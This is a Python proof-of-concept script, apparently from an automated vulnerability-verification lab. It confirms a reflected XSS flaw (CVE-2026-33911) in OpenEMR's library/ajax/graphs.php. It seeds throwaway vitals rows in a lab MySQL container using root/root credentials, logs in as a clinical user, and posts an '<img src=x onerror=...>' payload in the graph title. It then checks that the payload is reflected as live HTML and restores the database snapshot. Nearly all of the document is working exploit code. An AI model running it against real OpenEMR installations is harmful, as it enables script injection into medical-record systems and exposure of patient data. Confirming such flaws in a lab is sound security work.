#!/usr/bin/env python3
"""
CVE-2026-33911 - OpenEMR < 8.0.0.3 reflected XSS via graphs.php title (confirm; snapshot/restore)

library/ajax/graphs.php puts POST `title` into $graph_build['title'] and emits it with
json_encode() - WITHOUT JSON_HEX_TAG (so '<'/'>' are not escaped) and WITHOUT an
application/json Content-Type (defaults to text/html). HTML in `title` is therefore reflected
verbatim in a text/html response (reflected XSS) whenever the graph actually renders.

graphs.php requires the patients/med ACL and >= 2 data points, so this plants two throwaway
vitals rows for a patient (STEP-2 style), sets that patient active via ?pid=, POSTs a marked
HTML title, and confirms the payload is reflected verbatim in a non-JSON response. The seeded
vitals are rolled back (snapshot/restore). Nothing else is changed.

The payload is an <img onerror> tag: it contains no '/' or quotes, so json_encode() cannot alter
it, whether or not JSON_UNESCAPED_SLASHES is set. Its marker, amndrXSS7, is the confirm_pattern
declared in data/cve_2026_33911.json; M1 rejects a run whose output lacks it.

Default target: 8089 (8.0.0.0, < 8.0.0.3). Run as a clinical user (patients/med), e.g. admin.
The supplied account is used as-is: a user without patients/med (possibly the config's
Front-Office 'lowpriv' identity) is expected to be refused, and the response is then printed.
"""
import argparse, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import db_snapshot as dbs
from _amender_lib import session_login, get_csrf

MARKER = "amndrXSS7"
PAY = f"<img src=x onerror={MARKER}()>"
PID = 1001


def main():
    ap = argparse.ArgumentParser()
    # M3 re-runs the PoC with the short flags; without these aliases parse_known_args() silently
    # drops them and the PoC runs against its defaults.
    ap.add_argument("-t", "--target", default="http://127.0.0.1:8089")
    ap.add_argument("-u", "--user", default="admin")
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    a.target = a.target.rstrip("/")
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER.get(port)
    if dbc is None:
        print(f"[-] no lab DB container registered for port {port} in logs/lab_targets.json "
              f"(known ports: {sorted(dbs.DB_CONTAINER)})")
        return 3

    dbs.snapshot(port, ["form_vitals"])
    try:
        seed = dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO form_vitals (date,pid,user,groupname,authorized,activity,pulse) VALUES "
            f"(DATE_SUB(NOW(),INTERVAL 2 DAY),{PID},'admin','Default',1,1,70),"
            f"(DATE_SUB(NOW(),INTERVAL 1 DAY),{PID},'admin','Default',1,1,72)"))
        if seed.returncode != 0:
            print("[-] seeding form_vitals failed:", seed.stderr[:300])
            return 3
        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print(f"[-] login failed for user {a.user!r}"); return 2
        tok = get_csrf(sess, a.target, a.site)
        r = sess.post(a.target + "/library/ajax/graphs.php",
                      params={"site": a.site, "pid": PID},
                      data={"csrf_token_form": tok, "table": "form_vitals", "name": "pulse",
                            "title": PAY}, timeout=30, verify=False)
        ct = r.headers.get("content-type", "")
        raw = PAY in r.text
        non_json = "application/json" not in ct.lower()
        print(f"[proof] POST graphs.php?pid={PID} name=pulse as {a.user} -> http {r.status_code}, "
              f"content-type={ct!r}, len={len(r.text)}, csrf_token={'yes' if tok else 'MISSING'}")
        print(f"        raw HTML reflected verbatim={raw}, served_as_non_json={non_json}")
        if raw:
            i = r.text.find(PAY); print("        snippet:", r.text[max(0, i-30):i+len(PAY)+20])
        if raw and non_json:
            print("[+] CVE-2026-33911 CONFIRMED - title reflected verbatim as live HTML in a "
                  "non-JSON response (json_encode without JSON_HEX_TAG, no JSON content-type). "
                  "Reflected XSS.")
            return 0
        print("[-] not confirmed; response body:", repr(r.text[:300]))
        if not raw:
            print(f"[-] if this is an authorization refusal or an empty reply, check that "
                  f"{a.user!r} has the patients/med ACL (config 'identity')")
        return 2
    finally:
        dbs.restore(port, ["form_vitals"])


if __name__ == "__main__":
    sys.exit(main())
